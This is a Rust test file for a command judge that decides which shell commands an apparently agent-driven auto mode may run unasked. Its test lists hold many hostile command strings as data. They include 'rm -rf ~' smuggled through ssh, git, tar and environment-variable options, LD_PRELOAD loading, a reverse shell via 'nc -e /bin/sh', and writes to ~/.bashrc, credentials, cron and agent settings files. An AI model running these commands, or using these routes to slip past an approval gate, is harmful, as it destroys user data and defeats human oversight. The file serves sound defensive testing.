//! The hard list of auto mode, second table (`docs/SPEC.md`, "Automodus eines
//! Panes"; findings M1, M2, M3 and L2 of the review of `cee393bc`): a command
//! line handed to a program in an option, a setting or a variable; processes
//! that are ended without their number; files written where they run later or
//! give access, or deleted outside the directory. Each class with forms the
//! review does not name, and with the everyday forms beside them that run
//! unasked.

use mimir_judge::command::{auto_limits, Danger, Ground, HardLimit, Place};

const HOMES: [&str; 1] = ["/home/dev"];

/// A pane whose shell stands in a project.
fn project() -> Ground<'static> {
    Ground {
        place: Place {
            directory: Some("/home/dev/project"),
            homes: &HOMES,
            hook: None,
        },
        sure: true,
    }
}

fn limits(command: &str) -> Vec<HardLimit> {
    auto_limits(command, &[], &project())
}

fn all_ask(commands: &[&str]) {
    for command in commands {
        assert!(!limits(command).is_empty(), "{command}");
        // Less is known: never fewer questions.
        let nowhere = auto_limits(command, &[], &Ground::default());
        assert!(!nowhere.is_empty(), "nobody knows where: {command}");
    }
}

fn none_asks(commands: &[&str]) {
    for command in commands {
        let found = limits(command);
        assert!(found.is_empty(), "{command}: {found:?}");
    }
}

/// The production change this fails for: an option or a setting that names a
/// command being passed over as an argument (M1).
#[test]
fn a_command_in_an_option_or_a_setting_is_judged_as_one() {
    all_ask(&[
        // `ssh` and its kin.
        "ssh -o ProxyCommand='rm -rf ~' x",
        "ssh -oLocalCommand='sudo reboot' x",
        "ssh -o 'KnownHostsCommand sudo ls' x",
        "ssh x -o ProxyCommand='rm -rf ~'",
        "ssh -o proxycommand=\"$x\" y",
        "ssh -o SecurityKeyProvider=./x.so y",
        "ssh -F ./config x",
        "autossh -M 0 x -o ProxyCommand='rm -rf ~'",
        "scp -S 'rm -rf ~' a host:b",
        "scp -o ProxyCommand='rm -rf ~' a host:b",
        "sftp -b commands host",
        "sshfs -o ssh_command='rm -rf ~' host: mnt",
        "rsync -ae 'rm -rf ~' a host:b",
        "mosh --ssh='rm -rf ~' host",
        // Git: settings for one command.
        "git -c core.sshCommand='sudo reboot' fetch",
        "git -c alias.x='!rm -rf ~' x",
        "git -c user.name=x -c core.pager='rm -rf ~' log",
        "git -c mergetool.x.cmd='sudo ls' mergetool",
        "git -c gpg.ssh.program='rm -rf x' commit -S",
        "git -c core.hooksPath=../hooks commit",
        "git -c include.path=../x status",
        "git -c protocol.ext.allow=always fetch",
        "git --config-env=core.pager=X log",
        "git --exec-path=./x status",
        "git clone -c core.fsmonitor='rm -rf ~' u",
        "git clone --template=../x u",
        // Git: options and subcommands.
        "git submodule foreach 'rm -rf ~'",
        "git submodule foreach --recursive rm -rf x",
        "git submodule foreach \"$x\"",
        "git rebase -x 'sudo reboot' HEAD~3",
        "git rebase --exec='rm -rf x' main",
        "git rebase --exe 'rm -rf x' main",
        "git bisect run rm -rf ../x",
        "git bisect run sh -c 'rm x'",
        "git filter-branch --tree-filter 'rm -rf x' HEAD",
        "git difftool -x 'rm -rf' HEAD",
        "git clone -u 'rm -rf ~' u x",
        "git fetch --upload-pack='sudo ls' u",
        "git clone 'ext::sh -c reboot' x",
        // Others.
        "tar -I 'rm -rf x' -cf x.tar y",
        "tar cIf 'rm -rf x' x.tar y",
        "tar --info-script='sudo reboot' -cMf x.tar y",
        "split --filter='rm -rf ~' x",
        "sort --compress-program='rm -rf x' y",
        "rg --pre 'rm -rf x' foo",
        "man -P 'rm -rf x' ls",
        "curl -K options",
        "cargo --config target.x.runner=./y run",
        "make SHELL='rm -rf x' y",
        "cmake -E rm -rf x",
        "nc -e /bin/sh host 80",
        "gcc -wrapper rm,-rf,x y.c",
        "vim -c ':!rm x' y",
        "go test -exec 'sudo' ./...",
    ]);
}

/// The production change this fails for: a variable in front of a command
/// that names a program, or has one load code, being skipped (M1).
#[test]
fn a_command_in_a_variable_is_judged_as_one() {
    all_ask(&[
        "GIT_SSH_COMMAND='rm -rf ~' git fetch",
        "GIT_SSH_COMMAND=\"$x\" git fetch",
        "PAGER='sudo reboot' git log",
        "GIT_EDITOR='rm -rf ~' git commit",
        "env GIT_EDITOR='rm -rf ~' git commit",
        "timeout 5 env EDITOR='rm -rf ~' crontab -l",
        "LESSOPEN='|rm -rf %s' less x",
        "KUBE_EDITOR='rm -rf x' kubectl edit y",
        "RUSTC_WRAPPER='rm -rf x' cargo build",
        "CC='rm -rf x' make",
        "LD_PRELOAD=./x.so ls",
        "BASH_ENV=./x bash y.sh",
        "NODE_OPTIONS='--require ./x.js' node y.js",
        "GIT_CONFIG_COUNT=1 git status",
        "GIT_CONFIG_GLOBAL=./x git status",
        "GIT_EXEC_PATH=./x git status",
        "TAR_OPTIONS=--to-command=x tar xf y",
        "ANY_NAME='rm -rf ~' ./x",
    ]);
}

/// The production change this fails for: a program that runs the rest of its
/// words, or one nobody knows, hiding what it is handed (M1).
#[test]
fn a_command_behind_another_program_is_judged_as_one() {
    all_ask(&[
        "systemd-inhibit rm -rf ~",
        "systemd-inhibit --what=idle sudo reboot",
        "perf stat rm -rf ~",
        "perf stat -r 3 rm x",
        "hyperfine 'rm -rf ~'",
        "hyperfine --prepare 'rm -rf x' ls",
        "hyperfine --prepare='rm -rf x' ls",
        "npx rm x",
        "uv run rm x",
        "bundle exec sudo ls",
        "direnv exec . rm x",
        "ls | entr rm x",
        "cargo watch -s 'rm -rf x'",
        "systemd-inhibit perf stat hyperfine 'rm x'",
        // Known everywhere, held here against a change of the walk.
        "find . -exec sudo ls {} \\;",
        "xargs -a list rm",
        "nice -n 5 rm x",
        "timeout 5 sudo ls",
        "watch 'rm -rf x'",
        "env rm x",
        // Nobody knows these.
        "somewrap rm -rf ~",
        "somewrap --flag sudo ls",
        "somewrap --exec 'sudo reboot'",
        "somewrap --run-command='rm x'",
        "somewrap 'cd x && sudo ls'",
        "somewrap sh -c 'ls'",
        "somewrap dd if=x of=y",
    ]);
    // And the user's own patterns hold in a carried line.
    let own = vec![vec!["terraform".to_owned(), "destroy".to_owned()]];
    for command in [
        "git submodule foreach 'terraform destroy'",
        "PAGER='terraform destroy' git log",
    ] {
        let found = auto_limits(command, &own, &project());
        let is_own = |limit: &HardLimit| matches!(limit, HardLimit::Danger(Danger::Own(_)));
        assert!(found.iter().any(is_own), "{command}: {found:?}");
    }
}

/// The production change this fails for: every carried line asking, also one
/// that would run unasked by itself.
#[test]
fn a_harmless_carried_line_runs_unasked() {
    none_asks(&[
        "ssh -o BatchMode=yes -o ConnectTimeout=5 build@host uptime",
        "ssh -o ProxyCommand='nc %h %p' build@host uptime",
        "ssh -o UserKnownHostsFile=/dev/null build@host uptime",
        // Behind the host the options are those of the command there.
        "ssh build@host ls -F x",
        "scp -o BatchMode=yes a build@host:b",
        "rsync -a -e 'ssh -p 2222' src build@host:b",
        "git -c user.name=x commit -m 'rm the old file'",
        "git -c core.pager=cat log",
        "git -c alias.st=status st",
        "git -c core.hooksPath=/dev/null commit -m x",
        "git -c credential.helper= fetch",
        "git rebase -x 'cargo test' main",
        "git submodule foreach 'git status'",
        "git submodule foreach --recursive git pull",
        "git bisect run cargo test",
        "git clone -b main https://example.org/x.git",
        "GIT_SSH_COMMAND='ssh -p 2222' git fetch",
        "GIT_PAGER=cat git log",
        "PAGER= git log",
        "GIT_CONFIG_GLOBAL=/dev/null git status",
        "CC=clang make",
        "make CC=gcc -j4",
        "RUST_LOG=debug cargo test",
        "RUSTFLAGS='-C target-cpu=native' cargo build",
        "NODE_OPTIONS=--max-old-space-size=4096 npm run build",
        "PATH=./bin make",
        "tar -I zstd -cf x.tar.zst src",
        "sort --compress-program=gzip x",
        "npx tsc --noEmit",
        "uv run pytest -x",
        "perf stat -r 3 cargo build",
        "hyperfine 'cargo build'",
        "cargo watch -x test",
        "cargo --config net.git-fetch-with-cli=true build",
        "docker rm -f x",
        "npm rm x",
        "grep -rn 'rm -rf' src",
        "echo sudo rm -rf x",
        "man reboot",
    ]);
}

/// The production change this fails for: any way to end a process that is
/// not named by its number running unasked (M2).
#[test]
fn processes_are_ended_unasked_only_by_their_number() {
    for command in [
        "pgrep tmux | xargs kill -9",
        "pgrep x | xargs -r kill",
        "kill -9 $(pgrep x)",
        "kill $(pidof tmux)",
        "kill `pidof tmux`",
        "kill $PPID",
        "kill $!",
        "kill \"$pid\"",
        "kill $(cat server.pid)",
        "kill -TERM 1234 $x",
        "kill 0",
        "kill 1",
        "kill -9 -1",
        "kill -- -1234",
        "kill -s KILL -1234",
        "kill %?x",
        "env kill $x",
        "while read p; do kill $p; done",
        "find /proc -maxdepth 1 -exec kill {} \\;",
        "pkill node",
        "pkill -f server.js",
        "killall node",
        "killall5",
        "skill node",
        "fuser -k 8080/tcp",
        "fuser -vk x",
        "fuser --kill x",
        "npx kill-port 3000",
        "git submodule foreach 'pkill node'",
    ] {
        let found = limits(command);
        assert!(
            found.contains(&HardLimit::Processes),
            "{command}: {found:?}"
        );
    }
    none_asks(&[
        "kill 1234",
        "kill -9 1234 1235",
        "kill -s TERM 1234",
        "kill --signal=TERM -- 1234",
        "kill %1",
        "kill -l",
        "pgrep node",
        "fuser 8080/tcp",
    ]);
}

/// The production change this fails for: a program that writes to a place whose
/// files run later or give access, or deletes something outside the
/// directory, because its own form of naming the target is not read (M3).
#[test]
fn writing_where_it_runs_later_and_deleting_outside_asks_with_every_program() {
    all_ask(&[
        // Onto a file that runs later, from another machine or not.
        "scp host:x ~/.bashrc",
        "scp host:x ~/.config/autostart/",
        "scp host:.bashrc ~",
        "sftp host:x ~/.bashrc",
        "rsync host:x ~/.bashrc",
        "sort -o ~/.bashrc x",
        "sort -uo ~/.bashrc x",
        "sort --out=/home/dev/.bashrc x",
        "gcc -o ~/.local/bin/ls x.c",
        "gcc -o/home/dev/bin/ls x.c",
        "aarch64-linux-gnu-gcc-12 -o ~/bin/ls x.c",
        "go build -o ~/bin/ls .",
        "cp --target=/home/dev/.config/autostart x.desktop",
        "cp --target-dir ~/.config/autostart x.desktop",
        "mv --t=/home/dev/.local/bin x",
        "install -t ~/.config/systemd/user a.service",
        "ln -s a ~/.profile",
        "tee -a ../.zshrc",
        "sponge ~/.netrc",
        "dd if=x of=/home/dev/.gitconfig",
        "scp -r host:x ~",
        "rsync -a host:x/ ~/.config",
        "split x ~/bin/part",
        "patch ~/.bashrc x.diff",
        "patch -d ~ -i x.diff",
        "curl -o ~/.local/bin/x https://example.org/x",
        "pandoc x.md -o ~/.profile",
        "anything --output=/home/dev/.bashrc",
        "rustc --out-dir ~/.cargo/bin y.rs",
        "git archive -o ~/.bashrc HEAD",
        "ssh -E ~/.bashrc host uptime",
        "docker cp c:/x ~/.kube/config",
        "tar xfC x.tar ~",
        "unzip x.zip -d ~/.config",
        "zip ~/bin/x.zip a",
        "echo x > ~/.bashr?",
        "cp x .git/hoo*",
        "cp x /home/other/.bashrc",
        "echo x > ~other/.profile",
        "cp x /srv/other/.git/config",
        "echo '* * * * * x' > /var/spool/cron/crontabs/dev",
        // The settings of an agent, of the user and of a project.
        "echo x > ~/.claude/CLAUDE.md",
        "cp x ~/.claude.json",
        "cp x .claude/commands/y.md",
        "tee .mcp.json",
        "echo x > ~/.config/opencode/opencode.json",
        // Access.
        "echo x > ~/.aws/credentials",
        "cp x ~/.gnupg/gpg-agent.conf",
        // Taken away outside, by the rule of `rm`.
        "rsync -a --remove-source-files ../x/ y",
        "mv ~/notes y",
        "gzip /tmp/x",
        "zip -rm x.zip .",
        "zip -rm x.zip .config",
        "rmdir $x",
        "tar czf x.tgz --remove-files /srv/other",
        "tar -C /srv/other --remove-files -cf x.tgz y",
        "zip -rm x.zip /srv/other",
        "zip --move x.zip ../y",
        "7z a -sdel x.7z /srv/other",
        "gzip /srv/other/x",
        "zstd --rm ../x",
        "rename s/a/b/ /srv/other/a",
        "rmdir ../x",
        "trash ~/notes",
        "gio trash ~/notes",
        "git worktree remove ../x",
    ]);
    none_asks(&[
        "cp a.txt b.txt",
        "cp --target-directory=build a.txt",
        "cp a.txt /tmp/a.txt",
        "echo x > /var/tmp/x",
        "scp host:x .",
        "scp -r host:x /tmp/x",
        "scp a.txt host:/srv/other",
        "sort -o sorted.txt x",
        "gcc -O2 -Iinclude -o build/app x.c",
        "go build -o bin/app .",
        "tar czf x.tgz src",
        "tar xzf x.tgz -C build",
        "tar czf x.tgz --remove-files old",
        "zip -r x.zip src",
        "7z a x.7z src",
        "gzip x.log",
        "gzip -k /srv/other/x",
        "split x part",
        "git archive -o x.tar HEAD",
        "ps -o pid,comm",
        "grep -o foo /srv/other/x",
        "set -o pipefail",
        "docker cp c:/x build/y",
        "cp x .claude/worktrees/w/src/y",
    ]);
}

/// The owner's ruling: `rm` is asked about, overwriting is not. The production
/// change this fails for: a plain file outside the directory being asked about
/// because it lies there.
#[test]
fn writing_a_plain_file_outside_the_directory_runs_unasked() {
    none_asks(&[
        "echo x >> ~/notes.txt",
        "cp a.txt ~/notes",
        "cp a.txt /srv/other/a.txt",
        "cp a.txt ../a.txt",
        "cp -r src /srv/other",
        "mv a.txt /srv/other",
        "install -t /srv/other a",
        "cp --target=/srv/other a",
        "ln -s a ~/b",
        "tee ../x",
        "sponge ../x",
        "dd if=x of=/srv/other/y",
        "sed -i s/a/b/ /srv/other/*.txt",
        "scp host:x ~/notes",
        "scp -r host:x /srv/other",
        "rsync -a src/ /srv/other/src",
        "sort -o ~/sorted.txt x",
        "gcc -o ~/x x.c",
        "split x /srv/other/part",
        "patch /srv/other/x x.diff",
        "curl -o ~/x https://example.org/x",
        "pandoc x.md -o ~/x.html",
        "rustc --out-dir /srv/other y.rs",
        "git archive -o ~/x.tar HEAD",
        "docker cp c:/x ~/y",
        "tar cf /srv/other/x.tar a",
        "tar xfC x.tar /srv/other",
        "zip -r /srv/other/x.zip a",
    ]);
}

/// The production change this fails for: a variable that names a program
/// staying set in the shell of the pane without a question (L2).
#[test]
fn a_variable_that_names_a_program_does_not_stay_unasked() {
    for command in [
        "export GIT_EXTERNAL_DIFF=./x",
        "export GIT_ASKPASS=./x",
        "export SSH_ASKPASS=./x",
        "export GIT_SEQUENCE_EDITOR=./x",
        "export BROWSER=./x",
        "export RUSTC_WRAPPER=./x",
        "export NODE_OPTIONS='--require ./x.js'",
        "declare -x KUBE_EDITOR=./x",
        "GIT_SSH=./x",
        "read PATH",
        "read -r PAGER",
        "printf -v PATH ./bin",
        "for PATH in ./bin; do ls; done",
        "git maintenance start",
    ] {
        let found = limits(command);
        assert!(found.contains(&HardLimit::Lasts), "{command}: {found:?}");
    }
    // Written into the settings of a repository they stay as well.
    for command in [
        "git config mergetool.x.cmd ls",
        "git config url.x.insteadOf y",
    ] {
        let found = limits(command);
        assert!(found.contains(&HardLimit::StartupFile), "{command}");
    }
    none_asks(&[
        "export RUST_LOG=debug",
        "export NODE_OPTIONS=--max-old-space-size=4096",
        "export LESS=-R",
        "read name",
        "printf '%s' x",
        "for f in a b; do ls; done",
    ]);
}

/// The production change this fails for: lines inside lines without a bound,
/// read again for each program that may run them.
#[test]
fn carried_lines_inside_each_other_end_and_ask() {
    let nested = format!("{}ls", "npx -p x ".repeat(200));
    assert!(limits(&nested).contains(&HardLimit::Unread));
    let many = format!("{}make", "CC=gcc ".repeat(100));
    assert!(limits(&many).contains(&HardLimit::Unread));
}

/// The first of what is found is the reason a client is told. The production
/// change this fails for: "not all it runs stands on the line" being said of
/// an `rm` that does stand there.
#[test]
fn the_reason_told_is_what_the_carried_line_does() {
    for command in ["systemd-inhibit rm -rf ~", "hyperfine 'rm -rf x'"] {
        let first = limits(command).into_iter().next();
        assert_eq!(first, Some(HardLimit::RemoveInCompound), "{command}");
    }
}
